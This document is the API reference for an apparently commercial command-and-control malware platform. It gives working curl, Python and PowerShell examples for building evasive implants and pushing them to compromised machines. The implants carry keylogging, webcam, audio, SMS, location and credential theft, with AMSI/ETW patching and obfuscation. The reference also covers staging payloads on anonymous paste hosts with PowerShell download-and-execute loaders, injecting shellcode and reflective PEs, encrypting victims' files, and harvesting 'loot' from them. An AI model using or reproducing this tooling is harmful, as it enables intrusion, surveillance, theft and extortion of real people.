# API Reference

Every action available in the UI is also available as a REST API. Use this to automate operations, integrate with external tooling, write scripts that interact with sessions, or build your own dashboards.

---

## Authentication

All API requests must include a `Bearer` token in the `Authorization` header:

```http
Authorization: Bearer gvk_<your_api_key>
```

Create API keys in **Settings → API Keys**. Each key can optionally be scoped to restrict what it can access.

**Scope → allowed paths:**

| Scope | Grants access to |
|-------|-----------------|
| `sessions` | `/api/sessions/*` |
| `builds` | `/api/build*`, `/api/builds*`, `/api/download/*`, `/api/modules`, `/api/stage*`, `/api/payload/*` |
| `loot` | `/api/exfil/*` |
| `exfil` | `/api/exfil/*` |
| `settings` | `/api/settings/*`, `/api/auth/me` |
| *(empty — all scopes)* | Full access to all user-accessible endpoints |

If a key has no scopes set, it has full access. If scopes are set, requests to paths outside those scopes return `403`.

---

## Base URL

```
https://your-c2-server.com
```

All paths in this document are relative to that base.

---

## Making requests — full examples

The same request shown in four ways so you can pick what fits your tooling.

### Example: send a screenshot command to a session

**curl:**
```bash
curl -X POST https://your-c2-server.com/api/sessions/abc123/command \
  -H "Authorization: Bearer gvk_your_api_key_here" \
  -H "Content-Type: application/json" \
  -d '{"cmd": "screenshot", "arg": "continuous:10"}'
```

**Python (requests):**
```python
import requests

BASE = "https://your-c2-server.com"
KEY  = "gvk_your_api_key_here"

resp = requests.post(
    f"{BASE}/api/sessions/abc123/command",
    headers={"Authorization": f"Bearer {KEY}"},
    json={"cmd": "screenshot", "arg": "continuous:10"}
)
print(resp.json())
# → {"sent": "screenshot", "arg": "continuous:10", "session": "abc123", "via": "http"}
```

**JavaScript (fetch):**
```javascript
const BASE = "https://your-c2-server.com";
const KEY  = "gvk_your_api_key_here";

const resp = await fetch(`${BASE}/api/sessions/abc123/command`, {
  method: "POST",
  headers: {
    "Authorization": `Bearer ${KEY}`,
    "Content-Type": "application/json"
  },
  body: JSON.stringify({ cmd: "screenshot", arg: "continuous:10" })
});
const data = await resp.json();
console.log(data);
```

**PowerShell:**
```powershell
$headers = @{
    "Authorization" = "Bearer gvk_your_api_key_here"
    "Content-Type"  = "application/json"
}
$body = '{"cmd": "screenshot", "arg": "continuous:10"}'

Invoke-RestMethod `
    -Uri "https://your-c2-server.com/api/sessions/abc123/command" `
    -Method POST `
    -Headers $headers `
    -Body $body
```

---

### Example: list all active sessions

**curl:**
```bash
curl https://your-c2-server.com/api/sessions \
  -H "Authorization: Bearer gvk_your_api_key_here"
```

**Python:**
```python
sessions = requests.get(
    f"{BASE}/api/sessions",
    headers={"Authorization": f"Bearer {KEY}"}
).json()

for s in sessions:
    status = "ACTIVE" if s["active"] else "OFFLINE"
    print(f"{s['id']}  {s['os']:10}  {s['addr']:20}  {status}")
```

---

### Example: download a loot file

**curl:**
```bash
curl "https://your-c2-server.com/api/exfil/file/abc123_target01/20240101_120000_SCREENSHOT.png" \
  -H "Authorization: Bearer gvk_your_api_key_here" \
  --output screenshot.png
```

**Python:**
```python
# list all loot first to find rel_path values
files = requests.get(f"{BASE}/api/exfil/list", headers={"Authorization": f"Bearer {KEY}"}).json()

for f in files:
    if f["tag"] == "SCREENSHOT":
        data = requests.get(
            f"{BASE}/api/exfil/file/{f['rel_path']}",
            headers={"Authorization": f"Bearer {KEY}"}
        ).content
        with open(f["filename"], "wb") as fp:
            fp.write(data)
        print(f"saved {f['filename']} ({f['size']} bytes)")
```

---

### Example: trigger a build via API

**curl:**
```bash
curl -X POST https://your-c2-server.com/api/build \
  -H "Authorization: Bearer gvk_your_api_key_here" \
  -H "Content-Type: application/json" \
  -d '{
    "name": "target-01",
    "c2_host": "gate.yourdomain.com",
    "c2_port": 4443,
    "http_port": 8443,
    "transport": "http",
    "target": { "os": "windows", "arch": "x64" },
    "sleep": 30000,
    "jitter": 20,
    "capabilities": [
      { "name": "screenshot" },
      { "name": "shell" },
      { "name": "recon" }
    ]
  }'
```

**Python — build then download:**
```python
# 1. Trigger build
build = requests.post(
    f"{BASE}/api/build",
    headers={"Authorization": f"Bearer {KEY}"},
    json={
        "name": "target-01",
        "c2_host": "gate.yourdomain.com",
        "c2_port": 4443,
        "http_port": 8443,
        "transport": "http",
        "target": {"os": "windows", "arch": "x64"},
        "sleep": 30000,
        "jitter": 20,
        "capabilities": [
            {"name": "screenshot"},
            {"name": "shell"},
            {"name": "recon"}
        ]
    }
).json()

if build["status"] != "success":
    raise RuntimeError(build.get("error", "build failed"))

print(f"Build ID: {build['build_id']}")
print(f"Binary:   {build['binary']} ({build['binary_size']} bytes)")

# 2. Download the binary
binary = requests.get(
    f"{BASE}/api/download/{build['build_id']}/{build['binary']}",
    headers={"Authorization": f"Bearer {KEY}"}
).content

with open(build["binary"], "wb") as fp:
    fp.write(binary)
print(f"Saved to {build['binary']}")
```

---

### Example: patch all sessions to dormant mode before going dark

**Python:**
```python
sessions = requests.get(f"{BASE}/api/sessions", headers={"Authorization": f"Bearer {KEY}"}).json()
active   = [s for s in sessions if s["active"]]

for s in active:
    r = requests.post(
        f"{BASE}/api/sessions/{s['id']}/patch",
        headers={"Authorization": f"Bearer {KEY}"},
        json={"sleep": 14400000, "jitter": 50}  # 4 hours, 50% jitter
    ).json()
    print(f"{s['id']}  patched: {r['patched']}")
```

---

### Example: create a recon schedule that fires every day at 03:00

**curl:**
```bash
curl -X POST https://your-c2-server.com/api/schedules \
  -H "Authorization: Bearer gvk_your_api_key_here" \
  -H "Content-Type: application/json" \
  -d '{
    "session_id": "abc123",
    "command": "recon",
    "arg": "",
    "cron": "0 3 * * *"
  }'
```

---

### Example: create an API key with limited scope (sessions + loot only)

**curl:**
```bash
curl -X POST https://your-c2-server.com/api/settings/api-keys \
  -H "Authorization: Bearer gvk_your_existing_key" \
  -H "Content-Type: application/json" \
  -d '{"name": "read-only-loot", "scopes": ["sessions", "loot"], "expires_days": 30}'
```

**Response — store this immediately, it is not shown again:**
```json
{
  "ok": true,
  "key_id": "key_abc",
  "api_key": "gvk_abcdef1234567890abcdef1234567890abcdef1234567890abcdef12345678",
  "prefix": "gvk_abcd"
}
```

---

## Response format

All responses are JSON. Errors return a non-2xx status with:

```json
{ "error": "Human-readable message" }
```

**Common status codes:**

| Code | Meaning |
|------|---------|
| `200` | Success |
| `400` | Bad request — invalid parameters (check `error` field) |
| `401` | Not authenticated — missing or invalid API key |
| `403` | Forbidden — valid key but scope doesn't allow this endpoint, or permission denied |
| `404` | Not found — session, build, or file doesn't exist, or you don't own it |
| `409` | Conflict — e.g. session lock already held by another operator |
| `423` | Locked — session is locked, command rejected |
| `503` | Session connection lost — implant disconnected mid-send |

---

## Sessions

### List sessions

```http
GET /api/sessions
```

Returns all sessions belonging to your account.

**Response:**
```json
[
  {
    "id": "abc123",
    "addr": "1.2.3.4",
    "connected_at": 1720000000,
    "last_seen": 1720001234,
    "via": "http",
    "os": "windows",
    "active": true
  }
]
```

| Field | Description |
|-------|-------------|
| `id` | Session ID — use this in all other session endpoints |
| `addr` | Source IP (the gate's IP if using a gate) |
| `via` | Transport: `http`, `shell` (TCP), or `exfil` |
| `active` | `true` = currently connected; `false` = disconnected (may reconnect) |

---

### Send a command

```http
POST /api/sessions/{session_id}/command
Content-Type: application/json

{
  "cmd": "screenshot",
  "arg": "continuous:10"
}
```

`arg` is optional. See the **Command Reference** section for every command and argument format.

**Response:**
```json
{ "sent": "screenshot", "arg": "continuous:10", "session": "abc123", "via": "http" }
```

**Notes:**
- For HTTP-transport sessions the command is queued and delivered on the next check-in; it is not sent in real time
- Returns `423` if the session is locked by another operator

---

### Get / manage the command queue (HTTP sessions)

HTTP sessions have a pending command queue. Commands accumulate here and are flushed to the implant on the next check-in.

**Read queue:**
```http
GET /api/sessions/{session_id}/queue
→ { "queue": ["screenshot:continuous:10", "recon"] }
```

**Add to queue:**
```http
POST /api/sessions/{session_id}/queue
Content-Type: application/json

{ "cmd": "audio", "arg": "30" }
→ { "ok": true }
```

**Remove one item by index:**
```http
DELETE /api/sessions/{session_id}/queue/{index}
→ { "ok": true }
```

**Clear the entire queue:**
```http
DELETE /api/sessions/{session_id}/queue
→ { "ok": true }
```

---

### Hot-patch config

Change the implant's live configuration without rebuilding. Takes effect on the next check-in.

```http
POST /api/sessions/{session_id}/patch
Content-Type: application/json

{
  "sleep": 300000,
  "jitter": 30,
  "host": "newgate.example.com",
  "port": 443,
  "kill_date": 1730000000
}
```

All fields are optional — include only what you want to change.

| Field | Type | Range | Description |
|-------|------|-------|-------------|
| `sleep` | int | 100–86400000 | Sleep interval in milliseconds |
| `jitter` | int | 0–90 | Jitter percentage |
| `host` | string | — | New C2 hostname or IP |
| `port` | int | 1–65535 | New C2 TCP/HTTPS port |
| `http_port` | int | 1–65535 | New HTTP port (if different from TCP) |
| `kill_date` | int | — | Unix timestamp — implant self-terminates after this |

**Response:**
```json
{ "patched": ["sleep=300000", "jitter=30"], "session": "abc123" }
```

---

### Upgrade implant

Push a new implant build to an existing session in-memory. The session re-connects with the new configuration.

```http
POST /api/sessions/{session_id}/upgrade
Content-Type: application/json

{ "build_id": "your_build_id" }
```

---

### Load payload into session (BOF / PE / shellcode / .NET)

Upload and execute a payload in the context of the session process.

```http
POST /api/sessions/{session_id}/load
Content-Type: multipart/form-data

payload_file=<binary data>
loader_type=bof          (one of: bof, pe, shellcode, dotnet)
args=<optional string>
```

**`loader_type` options:**

| Value | Description |
|-------|-------------|
| `bof` | Beacon Object File — position-independent COFF |
| `pe` | Reflective PE load — runs a full DLL or EXE in-process |
| `shellcode` | Raw shellcode blob — injected and executed |
| `dotnet` | .NET assembly — run via CLR host |

---

### Tags

Attach searchable labels to sessions.

**Add tag:**
```http
POST /api/sessions/{session_id}/tags
Content-Type: application/json

{ "tag": "high-value" }
```

**List tags:**
```http
GET /api/sessions/{session_id}/tags
→ ["high-value", "finance-dept"]
```

**Remove tag:**
```http
DELETE /api/sessions/{session_id}/tags/{tag}
```

---

### Notes

Add operator notes to a session (markdown supported).

**Add note:**
```http
POST /api/sessions/{session_id}/notes
Content-Type: application/json

{ "text": "Found credentials at C:\\Users\\victim\\Documents\\creds.txt" }
→ { "id": "note_abc", "text": "...", "created_at": 1720001234 }
```

**List notes:**
```http
GET /api/sessions/{session_id}/notes
→ [{ "id": "note_abc", "text": "...", "user_id": "...", "created_at": 1720001234 }]
```

---

### Locking

Claim exclusive access to a session to prevent conflicting commands from multiple operators.

**Lock:**
```http
POST /api/sessions/{session_id}/lock
→ { "ok": true }
```
Returns `409` if already locked by someone else.

**Unlock:**
```http
DELETE /api/sessions/{session_id}/lock
→ { "ok": true }
```

**Check lock status:**
```http
GET /api/sessions/{session_id}/lock
→ { "locked": true, "user_id": "user_abc", "username": "alice" }
→ { "locked": false }
```

---

### Encrypt keys

When you trigger the `encrypt` command, the server generates and stores the encryption key. Retrieve it here.

```http
GET /api/sessions/{session_id}/encrypt_keys
→ [{ "key": "deadbeef...", "target": "C:\\Users\\victim\\Documents", "ts": "2024-01-01T00:00:00" }]
```

---

## Scheduled commands

Run commands on a cron schedule automatically — the server sends the command on each scheduled fire time.

### List schedules

```http
GET /api/schedules
GET /api/schedules?session_id={session_id}
```

### Create schedule

```http
POST /api/schedules
Content-Type: application/json

{
  "session_id": "abc123",
  "command": "screenshot",
  "arg": "",
  "cron": "0 * * * *"
}
```

| Field | Description |
|-------|-------------|
| `session_id` | Target session |
| `command` | Command name (same as `cmd` in the command endpoint) |
| `arg` | Optional argument |
| `cron` | Standard 5-field cron expression (`min hour dom mon dow`) |

**Cron examples:**

| Expression | Fires |
|-----------|-------|
| `*/5 * * * *` | Every 5 minutes |
| `0 * * * *` | Every hour |
| `0 9 * * 1-5` | 09:00 every weekday |
| `30 2 * * *` | 02:30 every day |

**Response:** `{ "id": "sched_abc", "next_run": 1720005000 }`

### Delete schedule

```http
DELETE /api/schedules/{sched_id}
→ { "ok": true }
```

### Enable / disable schedule

```http
POST /api/schedules/{sched_id}/toggle
→ { "ok": true, "enabled": false }
```

---

## Playbooks

Playbooks are saved command sequences that run automatically on a trigger (e.g. new session check-in).

### List playbooks

```http
GET /api/playbooks
```

### Get example playbooks

```http
GET /api/playbooks/examples
```

### Create playbook

```http
POST /api/playbooks
Content-Type: application/json

{
  "name": "First-Check-In",
  "description": "Run recon and screenshot on first check-in",
  "trigger_type": "new_session",
  "trigger_config": "",
  "steps": [
    { "cmd": "recon",      "arg": "",  "delay": 0 },
    { "cmd": "screenshot", "arg": "",  "delay": 5 }
  ],
  "enabled": true
}
```

| `trigger_type` | When it fires |
|---------------|--------------|
| `manual` | Only when run manually |
| `new_session` | Every time a new session connects |
| `reconnect` | Every time a disconnected session reconnects |

**`steps` fields:**

| Field | Description |
|-------|-------------|
| `cmd` | Command name |
| `arg` | Argument string (empty string if none) |
| `delay` | Seconds to wait after the previous step before sending this one |

### Get / update / delete playbook

```http
GET    /api/playbooks/{pb_id}
PUT    /api/playbooks/{pb_id}   (same body as POST)
DELETE /api/playbooks/{pb_id}
```

### Run playbook on a session manually

```http
POST /api/playbooks/{pb_id}/run/{session_id}
→ { "ok": true, "steps_queued": 2 }
```

### Enable / disable playbook

```http
POST /api/playbooks/{pb_id}/toggle
→ { "ok": true, "enabled": false }
```

---

## Builds

### List builds

```http
GET /api/builds
→ { "builds": [ { "build_id": "...", "name": "...", "transport": "http", "target_os": "windows", ... } ] }
```

### Trigger a new build

```http
POST /api/build
Content-Type: application/json

{
  "name": "implant-target-01",
  "c2_host": "gate.yourdomain.com",
  "c2_port": 4443,
  "http_port": 8443,
  "transport": "http",
  "target": { "os": "windows", "arch": "x64" },
  "sleep": 30000,
  "jitter": 20,
  "capabilities": [
    { "name": "screenshot", "interval": 60 },
    { "name": "keylogger" },
    { "name": "shell" },
    { "name": "recon" },
    { "name": "file_exfil" }
  ],
  "obfuscation": {
    "api_hashing": true,
    "ollvm": true,
    "cfg_flatten": true,
    "bogus_cf": true,
    "substitution": true,
    "string_obf": true
  },
  "evasion": {
    "sleep_obf": true,
    "etw_patch": true,
    "amsi_patch": true,
    "indirect_syscalls": true
  },
  "kill_date": 1730000000
}
```

The full set of options mirrors what the Build page UI offers. Common fields:

| Field | Description |
|-------|-------------|
| `name` | Label for the implant |
| `c2_host` | Gate hostname or IP |
| `c2_port` | Gate TCP port |
| `http_port` | Gate HTTP/WS port (HTTP transport only) |
| `transport` | `tcp`, `http`, `ws`, `dns` |
| `target.os` | `windows`, `linux`, `android` |
| `target.arch` | `x64`, `x86`, `arm64` |
| `sleep` | Sleep interval in milliseconds |
| `jitter` | Jitter % (0–90) |
| `capabilities` | Array of module objects (see Build page for all modules) |
| `kill_date` | Unix timestamp — implant exits after this |

**Response on success:**
```json
{
  "status": "success",
  "build_id": "abc123",
  "binary": "implant-target-01.exe",
  "binary_size": 245760
}
```

### Download a built binary

```http
GET /api/download/{build_id}/{filename}
```

Returns the binary file with `Content-Disposition: attachment`.

### View build source

```http
GET /api/builds/{build_id}/source
→ { "build_id": "...", "sources": { "main.c": "...", "mod_screenshot.c": "..." } }
```

### Delete a build

```http
DELETE /api/builds/{build_id}
```

---

## Staging / Delivery

### Stage a build (upload to public host)

Uploads the built binary to a temporary public host and generates loader scripts.

```http
POST /api/stage
Content-Type: application/json

{
  "build_id": "abc123",
  "host_method": "paste",
  "github_token": "",
  "gate_url": ""
}
```

| `host_method` | Description |
|--------------|-------------|
| `paste` | Upload to paste.rs (anonymous) |
| `file` | Upload to 0x0.st (anonymous) |
| `gist` | Upload to GitHub Gist (requires `github_token`) |
| `gate` | Host on the C2 server itself (no external upload) |

**Response:**
```json
{
  "url": "https://paste.rs/abc",
  "loaders": {
    "powershell": "IEX(New-Object Net.WebClient)...",
    "ps_oneliner": "powershell -w hidden -nop ...",
    "cmd": "@echo off\n...",
    "vbs": "Set objShell = ...",
    "hta": "<html>...",
    "jscript": "var s = ...",
    "c_loader": "#include <windows.h>..."
  }
}
```

### List / upload / delete hosted payloads

```http
GET    /api/payload/list
POST   /api/payload/upload          (multipart: file=<binary>)
DELETE /api/payload/{filename}
```

Payloads hosted here are accessible at `/payload/{filename}` without authentication — use for download links in loaders.

---

## Loot / Exfil

### List loot files

```http
GET /api/exfil/list
GET /api/exfil/list?after={unix_timestamp}
```

Returns all files collected from your sessions, newest first. Use `after` to only get files newer than a given timestamp (for polling).

**Response:**
```json
[
  {
    "filename": "20240101_120000_SCREENSHOT.png",
    "rel_path": "abc123_target01/20240101_120000_SCREENSHOT.png",
    "session": "abc123_target01",
    "tag": "SCREENSHOT",
    "size": 184320,
    "ts": 1704067200,
    "orig_path": ""
  }
]
```

**Tags:** `SCREENSHOT`, `WEBCAM`, `AUDIO`, `KEYLOG`, `FILE`, `RECON`, `CREDENTIALS`, `CLIPBOARD`, `CLIPBOARD_IMG`, `SMS`, `LOCATION`

### Download a loot file

```http
GET /api/exfil/file/{rel_path}
GET /api/exfil/file/{rel_path}?download=true
```

Without `?download=true`: returns the file inline with appropriate content type (good for images/audio).

With `?download=true`: forces `Content-Disposition: attachment`.

**Example:**
```
GET /api/exfil/file/abc123_target01/20240101_120000_SCREENSHOT.png
```

### Get a thumbnail (images only)

```http
GET /api/exfil/thumb/{rel_path}?w=320
```

Returns a JPEG thumbnail at width `w` (64–1920px, default 320). Cached server-side.

### Delete a loot file

```http
DELETE /api/exfil/file/{rel_path}
→ { "deleted": "abc123_target01/20240101_120000_SCREENSHOT.png" }
```

### List loot sessions (folders)

```http
GET /api/exfil/sessions
→ [{ "folder": "abc123_target01", "label": "target01 @ abc123", "file_count": 47 }]
```

---

## Account / Settings

### Get current user info

```http
GET /api/auth/me
```

```json
{
  "id": "user_abc",
  "username": "alice",
  "role": "user",
  "license_active": true,
  "license": { "tier": "windows_linux", "expires_at": 1730000000 }
}
```

### List your API keys

```http
GET /api/settings/api-keys
→ [{ "id": "...", "name": "ci-script", "prefix": "gvk_ab12", "scopes": ["sessions"], "expires_at": null, "last_used_at": 1720001234, "revoked": false }]
```

### Create an API key

```http
POST /api/settings/api-keys
Content-Type: application/json

{
  "name": "automation",
  "scopes": ["sessions", "loot"],
  "expires_days": 90
}
```

`scopes`: array of scope names, or empty array for full access. Max 10 active keys per account.

**Response — the key is only returned once:**
```json
{ "ok": true, "key_id": "key_abc", "api_key": "gvk_abcdef...", "prefix": "gvk_abcd" }
```

### Revoke an API key

```http
DELETE /api/settings/api-keys/{key_id}
→ { "ok": true }
```

---

## Automation patterns

### Poll for new loot since last check

```python
import requests, time

BASE = "https://your-c2.com"
KEY  = "gvk_your_api_key"
H    = {"Authorization": f"Bearer {KEY}"}

last_ts = int(time.time()) - 3600  # go back 1 hour on first run

while True:
    files = requests.get(f"{BASE}/api/exfil/list?after={last_ts}", headers=H).json()
    for f in files:
        print(f["tag"], f["rel_path"], f["size"])
        data = requests.get(f"{BASE}/api/exfil/file/{f['rel_path']}", headers=H).content
        open(f["filename"], "wb").write(data)
    if files:
        last_ts = files[0]["ts"]
    time.sleep(60)
```

### Send command to all active sessions

```python
sessions = requests.get(f"{BASE}/api/sessions", headers=H).json()
for s in sessions:
    if s["active"]:
        requests.post(f"{BASE}/api/sessions/{s['id']}/command",
                      json={"cmd": "screenshot"}, headers=H)
```

### Queue a command and wait for the loot file

```python
session_id = "abc123"

# queue the command
requests.post(f"{BASE}/api/sessions/{session_id}/queue",
              json={"cmd": "recon"}, headers=H)

# poll loot until a new RECON file appears
deadline = time.time() + 600  # 10 min timeout
seen = set()
while time.time() < deadline:
    files = requests.get(f"{BASE}/api/exfil/list", headers=H).json()
    for f in files:
        if f["tag"] == "RECON" and f["session"].startswith(session_id) and f["rel_path"] not in seen:
            seen.add(f["rel_path"])
            content = requests.get(f"{BASE}/api/exfil/file/{f['rel_path']}", headers=H).text
            print(content)
    time.sleep(10)
```

### Create a scheduled screenshot every hour

```python
session_id = "abc123"
requests.post(f"{BASE}/api/schedules",
              json={"session_id": session_id, "command": "screenshot", "arg": "", "cron": "0 * * * *"},
              headers=H)
```

### Patch all sessions to low-and-slow before going offline

```python
sessions = requests.get(f"{BASE}/api/sessions", headers=H).json()
for s in sessions:
    if s["active"]:
        requests.post(f"{BASE}/api/sessions/{s['id']}/patch",
                      json={"sleep": 3600000, "jitter": 50}, headers=H)
```
